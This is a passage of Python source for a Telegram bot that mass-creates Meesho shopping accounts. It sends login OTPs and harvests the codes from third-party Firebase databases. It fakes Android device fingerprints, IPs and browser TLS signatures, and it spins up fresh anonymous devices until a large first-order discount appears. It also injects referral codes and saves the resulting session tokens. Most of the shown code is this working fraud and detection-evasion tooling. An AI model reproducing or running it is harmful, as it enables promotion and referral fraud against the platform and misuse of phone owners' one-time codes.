    state = (state_resp.json() or {}).get("state")
    if not state:
        return {"ok": False, "error": "State failed"}
    intent_resp = session.post(
        f"https://user-auth.otpless.app/v3/lp/user/transaction/intent/{state}",
        headers={**headers, "content-type": "application/json; charset=utf-8"},
        json=_build_intent_body(phone, ts_id, in_id),
        timeout=15,
    )
    data = intent_resp.json() or {}
    leap = data.get("quantumLeap") or {}
    if not leap.get("uid") or not leap.get("channelAuthToken"):
        return {"ok": False, "error": f"OTP rejected: {json.dumps(data)[:200]}"}
    return {"ok": True, "session": {
        "state": state, "uid": leap["uid"], "token": leap["channelAuthToken"],
        "as_id": leap.get("asId", ""), "ts_id": ts_id, "in_id": in_id,
        "instance_id": uuid.uuid4().hex,
    }}

# =========================================================
# 🎯 FOD OFFER LOCK (ported from fod-api) + REFERRAL
# =========================================================
FOD_MAX_ROLLS = 30
_FOD_BRANDS = [
    ("samsung", ["SM-M315F", "SM-A525F", "SM-G991B", "SM-A236E", "SM-M127G"]),
    ("xiaomi", ["Redmi Note 10 Pro", "Redmi 9 Power", "POCO X3 Pro", "Redmi Note 11", "Mi 11 Lite"]),
    ("realme", ["realme 8 Pro", "realme C25S", "realme Narzo 30", "realme 7 Pro"]),
    ("oneplus", ["ONEPLUS A6003", "IN2025", "HD1901", "LE2121"]),
    ("oppo", ["CPH2069", "CPH2219", "CPH2505", "CPH2387"]),
    ("vivo", ["V2036", "V2045", "V2117", "V2011"]),
    ("motorola", ["motorola edge 20 pro", "moto g(60)", "moto g54"]),
]
_FOD_APPS = ["com.facebook.katana", "com.instagram.android", "in.amazon.mShop.android.shopping",
             "com.flipkart.android", "com.phonepe.app", "com.paytm.app", "com.truecaller",
             "in.swiggy.android", "com.zomato.app", "com.google.android.apps.maps"]

def _fod_identity(refer: str) -> dict:
    brand, models = random.choice(_FOD_BRANDS)
    model = random.choice(models)
    android = random.choice(["10", "11", "12", "13", "14"])
    uid = random.randint(100000, 999999)
    apps = ["com.whatsapp", "com.google.android.gms", "com.google.android.youtube"] + _FOD_APPS[:random.randint(3, 10)]
    p = {
        "from_language_modal": False, "offer_bucket": "",
        "brand": brand, "manufacturer": brand, "model": model,
        "os_version": android, "os": f"Android {android}", "platform": "android",
        "browser": f"Mozilla/5.0 (Linux; Android {android}; {model} Build/RKQ1.{uid}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
        "language": random.choice(["en", "hi", "en-IN", "hi-IN"]),
        "carrier": random.choice(["AirTel", "Jio", "Vodafone Idea", "BSNL"]),
        "connection_type": random.choice(["wifi", "wifi", "cellular"]),
        "screen_dpi": random.choice([400, 420, 440, 480]),
        "screen_width": random.choice([720, 1080, 1440]),
        "screen_height": random.choice([1600, 1920, 2340]),
        "apps_installed": [{"name": a, "package": a, "installed": True} for a in apps],
        "install_referrer": "utm_source=meesho-app-link",
    }
    if refer:
        # Referral link ko device ke install-referrer me bhejo (app install via referral)
        p["referrer_url"] = refer
        q = refer.split("?", 1)[1] if "?" in refer else ""
        p["install_referrer"] = q or f"utm_source=referral&utm_medium=app&referrer={refer}"
    return p

def _fod_headers(fctx: dict) -> dict:
    return {
        "accept": "application/json", "content-type": "application/json; charset=UTF-8",
        "user-agent": "okhttp/4.9.0", "authorization": MEESHO_AUTH,
        "app-version": "29.2", "app-version-code": "862", "app-session-count": "1",
        "country-iso": "in", "application-id": "com.meesho.supply",
        "app-sdk-version": "34", "app-client-id": "android", "shield-session-id": "",
        "app-iso-language-code": "en", "meesho-user-context": "anonymous",
        "xo": fctx.get("xo") or ANON_XO,
        "instance-id": fctx["instance_id"], "app-gaid": fctx["ga_id"],
        "app-session-id": fctx["app_session_id"],
    }

def _num(v):
    try:
        return float(v) if v is not None and str(v).strip() != "" else None
    except Exception:
        return None

def fod_new_context(http) -> Optional[dict]:
    fctx = {"instance_id": str(uuid.uuid4()), "ga_id": str(uuid.uuid4()),
            "app_session_id": str(uuid.uuid4()), "xo": ""}
    r = http.get(f"{MEESHO_API}/1.0/anonymous/config", headers=_fod_headers(fctx), timeout=12)
    j = (r.json() or {}) if r.status_code == 200 else {}
    xo = j.get("xo") or (j.get("xoox") or {}).get("xo") or r.headers.get("xo") or ANON_XO
    fctx["xo"] = xo
    return fctx

def fod_fetch_bucket(http, fctx: dict, refer: str):
    r = http.post(f"{MEESHO_API}/1.0/anonymous/fod-personalisation",
                  headers=_fod_headers(fctx), json=_fod_identity(refer), timeout=15)
    if r.status_code != 200:
        return None
    block = (r.json() or {}).get("surgical_first_order_discount_v3") or {}
    offer = block.get("offer") or {}
    b = _num(block.get("offer_bucket"))
    return b if b is not None else _num(offer.get("offer_bucket"))

def fod_roll_until(threshold: float, refer: str = "") -> dict:
    """Naye anonymous device banao jab tak FOD >= threshold na mile."""
    http = cffi_requests.Session(impersonate="chrome120")
    last = None
    for roll in range(1, FOD_MAX_ROLLS + 1):
        try:
            fctx = fod_new_context(http)
            if not fctx:
                logger.warning(f"  [FOD] roll {roll}: anonymous xo nahi mila")
                continue
            b = fod_fetch_bucket(http, fctx, refer)
            if b is not None:
                last = b
            logger.info(f"  [FOD] roll {roll}: ₹{b}")
            if b is not None and b >= threshold:
                fctx["bucket"] = b
                return {"ok": True, "fod": fctx, "rolls": roll}
        except Exception as e:
            logger.warning(f"  [FOD] roll {roll} error: {e}")
    return {"ok": False, "error": f"FOD ₹{threshold:g} nahi mila {FOD_MAX_ROLLS} rolls me (last ₹{last})"}

def offer_threshold() -> Optional[float]:
    m = re.search(r"\d+(?:\.\d+)?", offer_load() or "")
    return float(m.group()) if m else None

def refer_code(link: str) -> str:
    """Referral link se code nikaalo (…/invite/CODE, ?referral_code=CODE, ya sirf CODE)."""
    link = (link or "").strip()
    if not link:
        return ""
    m = re.search(r"(?:referr?al_code|refer_code|ref|code|invite_code)=([A-Za-z0-9_-]+)", link)
    if m:
        return m.group(1)
    m = re.search(r"/(?:invite|refer|r|referral)/([A-Za-z0-9_-]+)", link)
    if m:
        return m.group(1)
    return link if re.fullmatch(r"[A-Za-z0-9_-]{4,40}", link) else ""

def verify_meesho_otp(phone, otp, session):
    otp_headers = {"user-agent": OTPLESS_UA, "content-type": "application/json; charset=utf-8"}
    otp_body = {
        "selectedCountryCode": "91", "mobile": phone, "otp": otp,
        "value": f"91{phone}", "isOTPAutoRead": "false",
        "uid": session["uid"], "token": session["token"], "asId": session["as_id"],
        "origin": OTPLESS_ORIGIN, "version": "V4",
        "tsId": session["ts_id"], "inId": session["in_id"],
        "deviceInfo": json.dumps(DEVICE_INFO, separators=(",", ":")),
        "loginUri": OTPLESS_LOGIN_URI, "appId": OTPLESS_APP_ID,
        "isHeadless": True, "packageName": OTPLESS_PACKAGE, "package": OTPLESS_PACKAGE,
        "otpHash": OTPLESS_OTP_HASH, "platform": "HEADLESS",
    }
    http = cffi_requests.Session(impersonate="chrome120")
    verify_resp = http.post(
        f"https://user-auth.otpless.app/v3/lp/user/transaction/otp/{session['state']}",
        headers=otp_headers, json=otp_body, timeout=20,
    )
    data = verify_resp.json() or {}
    one_tap = data.get("oneTap") or {}
    token = one_tap.get("token")
    id_token = (one_tap.get("merchantUserInfo") or {}).get("idToken")
    if not token or not id_token:
        status = (data.get("authDetail") or {}).get("status", "FAILED")
        return {"ok": False, "error": f"OTP verify failed ({status})"}
    key = _gen_key()
    fodc = session.get("fod") or {}
    app_session_id = fodc.get("app_session_id") or uuid.uuid4().hex
    ga_id = fodc.get("ga_id") or str(uuid.uuid4())
    login_xo = fodc.get("xo") or ANON_XO
    login_body = {
        "login_type": "otpless",
        "otpless": {
            "token": token,
            "id_token": _aes_gcm_encrypt(id_token.encode(), key),
            "aes_key_encrypted": _rsa_encrypt(key),
            "version": "v2",
        },
        "ga_id": ga_id,
    }
    _rc = refer_code(refer_load())
    if _rc:
        login_body["referral_code"] = _rc
        login_body["referrer_code"] = _rc
    login_headers_variants = [
        {"authorization": MEESHO_AUTH, "app-version": "29.1", "app-version-code": "860", "instance-id": session["instance_id"], "country-iso": "in", "application-id": "com.meesho.supply", "app-session-id": app_session_id, "app-sdk-version": "30", "app-client-id": "android", "shield-session-id": "", "xo": login_xo, "app-iso-language-code": "en", "meesho-user-context": "anonymous", "content-type": "application/json; charset=UTF-8", "user-agent": "okhttp/4.9.0"},
        {"authorization": MEESHO_AUTH, "app-version": "29.1", "app-version-code": "860", "instance-id": session["instance_id"], "country-iso": "in", "application-id": "com.meesho.supply", "app-session-id": app_session_id, "app-sdk-version": "30", "app-client-id": "android", "shield-session-id": "", "app-iso-language-code": "en", "meesho-user-context": "anonymous", "content-type": "application/json; charset=UTF-8", "user-agent": "okhttp/4.9.0"},
        {"authorization": MEESHO_AUTH, "app-version": "29.1", "app-version-code": "858", "instance-id": session["instance_id"], "country-iso": "in", "application-id": "com.meesho.supply", "app-session-id": app_session_id, "app-sdk-version": "30", "app-client-id": "android", "xo": login_xo, "app-iso-language-code": "en", "meesho-user-context": "anonymous", "content-type": "application/json; charset=UTF-8", "user-agent": "okhttp/4.9.0"},
    ]
    last_err = ""
    if fodc:
        for h in login_headers_variants:
            h["app-gaid"] = ga_id
    for attempt, login_headers in enumerate(login_headers_variants):
        login_resp = http.post(f"{MEESHO_API}/2.0/user/login", headers=login_headers, json=login_body, timeout=20)
        logger.info(f"  Login attempt {attempt+1} http {login_resp.status_code}")
        if login_resp.status_code == 200:
            ldata = login_resp.json() or {}
            user = ldata.get("user") or {}
            xo = (ldata.get("xoox") or {}).get("xo") or ""
            if xo:
                return {"ok": True, "user_id": user.get("user_id"),
                        "phone": user.get("phone") or phone, "xo": xo,
                        "instance_id": session["instance_id"],
                        "app_session_id": app_session_id, "ga_id": ga_id,
                        "is_new": bool(user.get("new"))}
            last_err = f"No xo: {json.dumps(ldata)[:200]}"
            continue
        last_err = f"Login HTTP {login_resp.status_code}: {login_resp.text[:200]}"
        if login_resp.status_code == 500:
            time.sleep(1.2)
            continue
    return {"ok": False, "error": last_err}

# =========================================================
# 🧾 ORDER HISTORY CHECK (zero-order filter)
# =========================================================
MEESHO_ORDERS_URL = f"{MEESHO_API}/3.0/user/orders"

def _fmt_order_date(ms) -> str:
    try:
        # IST = UTC + 5:30
        return datetime.fromtimestamp(int(ms) / 1000 + 5.5 * 3600, tz=timezone.utc).strftime("%d %b %Y %H:%M IST")
    except Exception:
        return "—"

def check_order_history(login_res: dict, phone: str) -> dict:
    """Hit Meesho user/orders. Returns:
       {ok: bool, zero: bool, last_date: str|None, last_status: str|None, count: int}"""
    try:
        user_id = login_res.get("user_id")
        u_token = base64.b64encode(f"+91{phone}".encode()).decode()
        headers = {
            "authorization": MEESHO_AUTH,
            "app-version": "29.1",
            "app-version-code": "860",
            "instance-id": login_res.get("instance_id", uuid.uuid4().hex),
            "country-iso": "in",
            "application-id": "com.meesho.supply",
            "app-session-id": login_res.get("app_session_id", uuid.uuid4().hex),
            "app-sdk-version": "30",
            "app-client-id": "android",
            "xo": login_res.get("xo", ""),
            "shield-session-id": "",
            "app-iso-language-code": "en",
            "app-user-id": str(user_id or ""),
            "u-token": u_token,
            "meesho-user-context": "logged_in",
            "content-type": "application/json; charset=UTF-8",
            "user-agent": "okhttp/4.9.0",
        }
        # Primary body: Meesho 3.0 orders expects paging-only shape.
        # Fallback body: older "limit" shape without unsupported filters.
        bodies = [
            {"cursor": None, "page_size": 10, "query": None, "filters": {}},
            {"limit": 10, "cursor": None, "query": None, "filters": {}},
        ]
        http = cffi_requests.Session(impersonate="chrome120")
        r = None
        last_err = ""
        for body in bodies:
            r = http.post(MEESHO_ORDERS_URL, headers=headers, json=body, timeout=15)
            if r.status_code == 200:
                break
            last_err = f"HTTP {r.status_code}: {(r.text or '')[:160]}"
        if r is None or r.status_code != 200:
            # 🔍 DIAGNOSTIC: full dump
            try:
                logger.warning(f"[ORDER-CHECK FAIL] status={r.status_code if r else 'None'}")
                logger.warning(f"[ORDER-CHECK FAIL] url={MEESHO_ORDERS_URL}")
                logger.warning(f"[ORDER-CHECK FAIL] req_headers={dict(headers)}")
                logger.warning(f"[ORDER-CHECK FAIL] req_body_last={body}")
                logger.warning(f"[ORDER-CHECK FAIL] resp_headers={dict(r.headers) if r else {}}")
                logger.warning(f"[ORDER-CHECK FAIL] resp_body={(r.text or '')[:800] if r else ''}")
            except Exception as _e:
                logger.warning(f"[ORDER-CHECK FAIL] dump error: {_e}")
            return {"ok": False, "zero": False, "last_date": None,
                    "last_status": None, "count": 0,
                    "error": last_err or "HTTP error"}

        data = r.json() or {}
        orders = data.get("sub_order_list") or []
        if not orders:
            return {"ok": True, "zero": True, "last_date": None,
                    "last_status": None, "count": 0}
        latest = max(orders, key=lambda o: o.get("created_date") or 0)
        order_details = []
        for o in orders:
            order_details.append({
                "id": o.get("sub_order_id") or o.get("order_id") or "—",
                "date": _fmt_order_date(o.get("created_date")),
                "status": o.get("sub_order_status") or "—",
            })
        return {
            "ok": True, "zero": False,
            "last_date": _fmt_order_date(latest.get("created_date")),
            "last_status": latest.get("sub_order_status") or "—",
            "count": len(orders),
            "orders": order_details,
        }

    except Exception as e:
        logger.error(f"[order-check] {phone}: {e}")
        return {"ok": False, "zero": False, "last_date": None,
                "last_status": None, "count": 0, "error": str(e)[:120]}

# =========================================================
# 🤖 BOT GLOBALS
# =========================================================
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher(storage=MemoryStorage())
BOT_START_TIME = time.time()

class S(StatesGroup):
    FB_INPUT = State()
    TXT_UPLOAD = State()
    ADD_FB = State()
    SET_OFFER = State()
    SET_REFER = State()
    SEARCH_NUM = State()
    PROCESSING = State()
    START_SCAN = State()

# user db
def load_users():
    try:
        if os.path.exists(USER_DB_FILE):
            with open(USER_DB_FILE, 'r') as f:
                return set(json.load(f))
    except Exception:
        pass
    return set()

def save_users(users):
    try:
        with open(USER_DB_FILE, 'w') as f:
            json.dump(list(users), f)
    except Exception:
        pass

USER_DB = load_users()
def add_user(uid):
    if uid not in USER_DB:
        USER_DB.add(uid); save_users(USER_DB)

# =========================================================
# 📱 DEVICE PRESETS
# =========================================================
DEVICE_PRESETS = [
    {"make":"Realme","model":"Narzo 70 Pro","build":"UP1A.231005.007","android":"14","sw":1080,"sh":2412,"dpi":480},
    {"make":"Xiaomi","model":"Redmi Note 12","build":"TP1A.220905.001","android":"13","sw":1080,"sh":2400,"dpi":440},
    {"make":"Samsung","model":"Galaxy M14","build":"UP1A.231005.007","android":"14","sw":1080,"sh":2408,"dpi":450},
    {"make":"Vivo","model":"Y27","build":"TP1A.220624.014","android":"13","sw":720,"sh":1612,"dpi":320},
    {"make":"OPPO","model":"A78","build":"TP1A.220905.001","android":"13","sw":1080,"sh":2412,"dpi":480},
    {"make":"POCO","model":"X5 Pro","build":"TKQ1.221013.002","android":"13","sw":1080,"sh":2400,"dpi":440},
    {"make":"Realme","model":"Narzo 60","build":"TP1A.220905.001","android":"13","sw":1080,"sh":2400,"dpi":450},
]

def _rand_fcm_token() -> str:
    head = secrets.token_urlsafe(9).replace("_","a").replace("-","b")[:11]
    body = "APA91b" + secrets.token_urlsafe(130).replace("_","c").replace("-","d")[:140]
    return f"{head}:{body}"

def _rand_ip() -> str:
    return f"{random.randint(14,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

def build_identity(instance_id: str, gaid: str, app_session_id: str) -> dict:
    d = random.choice(DEVICE_PRESETS)
    return {
        "instance_id": instance_id,
        "gaid": gaid,
        "android_id": secrets.token_hex(8),
        "media_id": secrets.token_hex(32),
        "app_session_id": app_session_id,
        "make": d["make"], "model": d["model"], "build": d["build"], "android": d["android"],
        "dalvik_ua": f"Dalvik/2.1.0 (Linux; U; Android {d['android']}; {d['model']} Build/{d['build']}) otplesssdk",
        "connection_type": "WIFI", "carrier": "",
        "screen_width": d["sw"], "screen_height": d["sh"], "screen_dpi": d["dpi"],
        "fcm_token": _rand_fcm_token(),
        "xff": _rand_ip(),
        "anon_xo": ANON_XO,
        "_referral_done": True,
        "gender": random.choice(["Male","Female"]),
        "age_group": random.choice(["19-24","25-34","18-24","35-44"]),
    }

# =========================================================
# 🏷 OFFER & REFER LINK MANAGEMENT (Requirement 6)
# =========================================================
OFFER_FILE = "offer.json"
REFER_FILE = "refer_link.json"

def offer_load() -> str:
    try:
        if os.path.exists(OFFER_FILE):
            with open(OFFER_FILE, "r", encoding="utf-8") as f:
                return (json.load(f).get("offer") or "").strip()
    except Exception:
        pass
    return ""

def offer_save(text: str) -> None:
    try:
        with open(OFFER_FILE, "w", encoding="utf-8") as f:
            json.dump({"offer": (text or "").strip()}, f)
    except Exception as e:
        logger.error(f"offer save: {e}")

OFFER_WAITING = {"on": False}   # True = offer pe JSON mil gaya, naye offer ka wait

def offer_display() -> str:
    v = offer_load()
    return f"🔒 <code>{v}</code>" if v else "<i>not set</i>"

def refer_load() -> str:
    try:
        if os.path.exists(REFER_FILE):
            with open(REFER_FILE, "r", encoding="utf-8") as f:
                return (json.load(f).get("refer_link") or "").strip()
    except Exception:
        pass
    return ""

def refer_save(text: str) -> None:
    try:
        with open(REFER_FILE, "w", encoding="utf-8") as f:
            json.dump({"refer_link": (text or "").strip()}, f)
    except Exception as e:
        logger.error(f"refer save: {e}")

def refer_display() -> str:
    v = refer_load()
    return f"🔗 <code>{v}</code>" if v else "<i>not set</i>"


class LiveState:
    def __init__(self):
        self.active_firebase: str = "—"
        self.active_firebase_name: str = "—"
        self.current_phone: str = "—"
        self.current_device: str = "—"
        self.queue_remaining: int = 0
        self.total_in_batch: int = 0
        self.batch_index: int = 0
        self.success: int = 0
        self.failed: int = 0
        self.timeout: int = 0
        self.skipped_with_orders: int = 0
        self.last_otp: str = "—"
        self.last_phone: str = "—"
        self.last_skipped_phone: str = "—"
        self.last_skipped_date: str = "—"
        self.last_update_ts: float = time.time()
        self.started_at: Optional[float] = None
        self.running: bool = False

    def mark(self):
        self.last_update_ts = time.time()

    def speed_per_min(self) -> float:
        if not self.started_at:
            return 0.0
        elapsed = max(1.0, time.time() - self.started_at)
        return (self.success + self.failed) / (elapsed / 60.0)

LIVE = LiveState()

# Firebase queue
FB_SCAN_QUEUE: List[str] = []
_queue_running = False
_queue_lock = asyncio.Lock()

async def enqueue_firebase(url: str, user_id: int, chat_id: int):
    global _queue_running
    async with _queue_lock:
        FB_SCAN_QUEUE.append(url)
        if _queue_running:
            await bot.send_message(chat_id,
                f"📋 <b>Queued:</b> {fb_short_name(url)}\n"
                f"⏳ Position: #{len(FB_SCAN_QUEUE)}\n"
                f"Current scan khatam hote hi start hoga.",
                reply_markup=kb_cancel())
            return
    await _run_queue(user_id, chat_id)

async def _run_queue(user_id: int, chat_id: int):
    global _queue_running
    async with _queue_lock:
        if _queue_running:
            return
        _queue_running = True

    try:
        while True:
            async with _queue_lock:
                if not FB_SCAN_QUEUE or ctx(user_id).cancelled:
                    break
                url = FB_SCAN_QUEUE.pop(0)
                remaining = len(FB_SCAN_QUEUE)

            LIVE.total_in_batch = remaining + 1
            LIVE.batch_index += 1

            status_msg = await bot.send_message(chat_id,
                f"🚀 <b>Processing Firebase</b>\n"
                f"🔥 {fb_short_name(url)}\n"
                f"📋 Queue remaining: {remaining}",
                reply_markup=kb_cancel())

            await process_single_firebase(user_id, chat_id, url,
                                          send_summary=True, progress_msg=status_msg)

            LIVE.active_firebase_name = f"✅ Done: {fb_short_name(url)}"
            LIVE.mark()
            await asyncio.sleep(1)
        await scan_complete_alert(chat_id)
    finally:
        async with _queue_lock:
            _queue_running = False
        LIVE.running = False
        LIVE.mark()

STATUS_WATCHERS: Dict[int, int] = {}
_status_task: Optional[asyncio.Task] = None

# =========================================================
# 🎨 KEYBOARDS
# =========================================================
def kb_home(is_admin: bool) -> InlineKeyboardMarkup:
    rows = [
        [B("🔐 Single Firebase", callback_data="go_single"),
         B("📄 Bulk TXT Upload", callback_data="go_txt")],
        [B("▶️ Start Scan", callback_data="start_scan_home"),
         B("⏹ Stop Scan", callback_data="cancel_proc")],
        [B("📱 Numbers",  callback_data="nums:0"),
         B("📥 Download All", callback_data="dl_all")],
        [B("🔥 Firebase Manager", callback_data="fbm"),
         B("🔍 Search Number", callback_data="search")],
        [B("📊 Live Status", callback_data="status"),
         B("❓ Help", callback_data="help")],
        [B("🏷 Set Offer", callback_data="set_offer"),
         B("🔗 Set Refer Link", callback_data="set_refer")],
    ]
    if is_admin:
        rows.append([B("👑 Admin Panel", callback_data="admin")])
    rows.append([B("🔄 Refresh Home", callback_data="home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_back_home(back_cb: str = "home") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("🔙 Back", callback_data=back_cb),
         B("🏠 Home", callback_data="home")],
    ])

def kb_cancel() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("⏹ Cancel", callback_data="cancel_proc"),
         B("🏠 Home",   callback_data="home")],
    ])

def kb_status() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("🔄 Refresh", callback_data="status"),
         B("⏹ Close Live", callback_data="status_close")],
        [B("🔙 Back", callback_data="home"),
         B("🏠 Home", callback_data="home")],
    ])

def kb_numbers(page: int, total: int, search: Optional[str] = None) -> InlineKeyboardMarkup:
    per = 10
    offset = page * per
    rows_db, _ = db_list(offset=offset, limit=per, search=search)
    rows = []
    for r in rows_db:
        tag = "🆕" if r["is_new"] else "🔁"
        fb = fb_short_name(r["firebase_source"] or "")
        rows.append([B(f"{tag} {human_phone(r['phone'])}  ·  🔥 {fb}",
            callback_data=f"num:{r['id']}:{page}"
        )])
    nav = []
    if page > 0:
        nav.append(B("⬅️ Prev", callback_data=f"nums:{page-1}"))
    nav.append(B(f"📄 {page+1}/{max(1,(total+per-1)//per)}", callback_data="noop"))
    if offset + per < total:
        nav.append(B("Next ➡️", callback_data=f"nums:{page+1}"))
    if nav:
        rows.append(nav)
    rows.append([
        B("🔍 Search", callback_data="search"),
        B("📦 ZIP All", callback_data="dl_all"),
    ])
    rows.append([
        B("🔙 Back", callback_data="home"),
        B("🏠 Home", callback_data="home"),
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_num_detail(nid: int, page: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("📥 Download .json", callback_data=f"dl:{nid}")],
        [B("🗑 Delete", callback_data=f"del:{nid}:{page}"),
         B("📱 All numbers", callback_data=f"nums:{page}")],
        [B("🔙 Back", callback_data=f"nums:{page}"),
         B("🏠 Home", callback_data="home")],
    ])

def kb_fbm() -> InlineKeyboardMarkup:
    data = fb_list_load()
    rows = []
    current_row = []
    for i, item in enumerate(data[:50]):
        name = fb_short_name(item["url"])
        on = "🟢" if item.get("enabled", True) else "⚪️"
        current_row.append(B(f"{on} {name}", callback_data=f"fb_manage_single:{i}"))
        if len(current_row) == 5:
            rows.append(current_row)
            current_row = []
    if current_row:
        rows.append(current_row)
        
    rows.append([B("➕ Add Firebase", callback_data="fb_add")])
    if data:
        rows.append([B("🗑 Clear All Firebases", callback_data="fb_clear_all")])
    enabled = [item for item in data if item.get("enabled", True)]
    if enabled:
        rows.append([B("▶️ Start Scan All Enabled", callback_data="fb_scan_all")])
    rows.append([B("🔙 Back", callback_data="home"),
                 B("🏠 Home", callback_data="home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_single_manage(idx: int) -> InlineKeyboardMarkup:
    data = fb_list_load()
    if 0 <= idx < len(data):
        item = data[idx]
        on_text = "⚪️ Disable" if item.get("enabled", True) else "🟢 Enable"
    else:
        on_text = "Toggle"
    return InlineKeyboardMarkup(inline_keyboard=[
        [B(on_text, callback_data=f"fb_toggle:{idx}"),
         B("🧪 Test", callback_data=f"fb_test:{idx}")],
        [B("🗑 Delete", callback_data=f"fb_del:{idx}")],
        [B("🔙 Back to Manager", callback_data="fbm"),
         B("🏠 Home", callback_data="home")],
    ])

def kb_admin() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("📊 Stats", callback_data="a_stats"),
         B("👥 Users", callback_data="a_users")],
        [B("🧹 Clear DB", callback_data="a_clear"),
         B("🔄 Refresh", callback_data="admin")],
        [B("🔙 Back", callback_data="home"),
         B("🏠 Home", callback_data="home")],
    ])

# =========================================================
# 📊 LIVE STATUS SCREEN (Requirement 6 Display)
# =========================================================
def render_status_text() -> str:
    up = fmt_duration(time.time() - BOT_START_TIME)
    total = db_count()
    speed = LIVE.speed_per_min()
    state = "🟢 RUNNING" if LIVE.running else "🟡 IDLE"
    txt = (
        f"📊 <b>LIVE STATUS</b>  ·  {state}\n"
        f"<code>{BAR}</code>\n"
        f"🤖 <b>Bot:</b> v{BOT_VERSION}\n"
        f"🕒 <b>Uptime:</b> {up}\n"
        f"👑 <b>Admins:</b> {len(ADMIN_IDS)}  ·  👥 <b>Users:</b> {len(USER_DB)}\n"
        f"<code>{BAR}</code>\n"
        f"🔥 <b>Active Firebase:</b>\n"
        f"   {DOT} <b>{LIVE.active_firebase_name}</b>\n"
        f"   <code>{(LIVE.active_firebase or '—')[:60]}</code>\n"
        f"📄 <b>Batch:</b> {LIVE.batch_index}/{LIVE.total_in_batch or '—'}\n"
        f"📋 <b>Queue:</b> {len(FB_SCAN_QUEUE)} pending\n"
        f"<code>{BAR}</code>\n"
        f"📱 <b>Current Number:</b> <code>{human_phone(LIVE.current_phone)}</code>\n"
        f"📟 <b>Device:</b> {LIVE.current_device}\n"
        f"⏳ <b>Queue remaining:</b> {LIVE.queue_remaining}\n"
        f"<code>{BAR}</code>\n"
        f"✅ <b>Success:</b> {LIVE.success}   "
        f"❌ <b>Failed:</b> {LIVE.failed}   "
        f"⏱ <b>Timeout:</b> {LIVE.timeout}\n"
        f"⚡ <b>Speed:</b> {speed:.1f}/min\n"
        f"<code>{BAR}</code>\n"
        f"🧾 <b>Last OTP:</b> <code>{LIVE.last_otp}</code>  on  <code>{human_phone(LIVE.last_phone)}</code>\n"
        f"💾 <b>Stored JSONs:</b> {total}\n"
        f"🏷 <b>Locked Offer:</b> {offer_display()}\n"
        f"🔗 <b>Refer Link:</b> {refer_display()}\n"
        f"🕰 <b>Updated:</b> {datetime.fromtimestamp(LIVE.last_update_ts).strftime('%H:%M:%S')}"
    )
    return txt

async def _status_refresher():
    while True:
        try:
            await asyncio.sleep(2.0)
            if not STATUS_WATCHERS:
                continue
            text = render_status_text()
            dead = []
            for chat_id, msg_id in list(STATUS_WATCHERS.items()):
                try:
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=msg_id,
                        text=text, parse_mode=ParseMode.HTML,
                        reply_markup=kb_status(),
                    )
                except Exception:
                    dead.append(chat_id)
            for c in dead:
                STATUS_WATCHERS.pop(c, None)
        except asyncio.CancelledError:
            return
        except Exception as e:
            logger.error(f"status refresher: {e}")

# =========================================================
# 🚀 WORKER SIDE (Requirements 2, 3, 4, 5)
# =========================================================
async def auto_create_meesho(phone, device_id, fb_url, is_cancelled_cb):
    try:
        fod_ctx = None
        thr = offer_threshold()
        if thr:
            logger.info(f"[{phone}] Locking FOD >= ₹{thr:g} ...")
            roll = await asyncio.to_thread(fod_roll_until, thr, refer_load())
            if not roll.get("ok"):
                return {"success": False, "error": roll.get("error")}
            fod_ctx = roll["fod"]
            logger.info(f"[{phone}] FOD locked ₹{fod_ctx['bucket']:g} (rolls={roll['rolls']})")
        trigger_time_ms = int(time.time() * 1000)
        logger.info(f"[{phone}] Sending Meesho OTP...")
        otp_res = send_meesho_otp(phone)
        if not otp_res.get("ok"):
            return {"success": False, "error": f"OTP send failed: {otp_res.get('error','?')}"}
        if fod_ctx:
            otp_res["session"]["fod"] = fod_ctx
            otp_res["session"]["instance_id"] = fod_ctx["instance_id"]
        otp = await poll_meesho_otp(fb_url, device_id, trigger_time_ms,
                                    timeout=OTP_TIMEOUT_SECONDS,
                                    is_cancelled=is_cancelled_cb)
        if is_cancelled_cb and is_cancelled_cb():
            return {"success": False, "error": "Cancelled"}
        if not otp:
            return {"success": False, "error": "OTP timeout — Firebase me Meesho OTP nahi mila"}
        res = verify_meesho_otp(phone, otp, otp_res["session"])
        if res.get("ok"):
            phone_str = str(res["phone"])
            account_json = {
                "mobile": phone_str,
                "user_id": res["user_id"],
                "phone": phone_str if phone_str.startswith("+") else f"+91{phone_str}",
                "xo": res["xo"],
                "ox": base64.urlsafe_b64encode(secrets.token_bytes(64)).decode().rstrip("=")[:88] + "Q",
                "instance_id": res["instance_id"],
                "gaid": res["ga_id"],
                "identity": build_identity(res["instance_id"], res["ga_id"], res["app_session_id"]),
            }
            return {"success": True, "otp": otp, "account_json": account_json,
                    "user_id": res["user_id"], "is_new": res.get("is_new", True),
                    "instance_id": res["instance_id"],
                    "app_session_id": res["app_session_id"],
                    "xo": res["xo"], "ga_id": res["ga_id"],
                    "fod_bucket": (fod_ctx or {}).get("bucket")}
        else:
            return {"success": False, "error": res.get("error","Verify failed"), "otp": otp}
    except asyncio.CancelledError:
        raise
    except Exception as e:
        logger.error(f"[{phone}] {e}\n{traceback.format_exc()}")
        return {"success": False, "error": str(e)[:200]}

class SessionCtx:
    def __init__(self):
        self.cancelled = False
        self.lock = asyncio.Lock()
        self.worker_tasks: List[asyncio.Task] = []
        self.device_queue: List[Tuple[str, List[str], str]] = []  # (device_id, phones_list, name)
        self.next_index = 0

_sessions: Dict[int, SessionCtx] = {}
def ctx(uid): 
    if uid not in _sessions:
        _sessions[uid] = SessionCtx()
    return _sessions[uid]

async def _worker(ses: SessionCtx, user_id: int, chat_id: int, fb_url: str):
    while True:
        if ses.cancelled: return
        async with ses.lock:
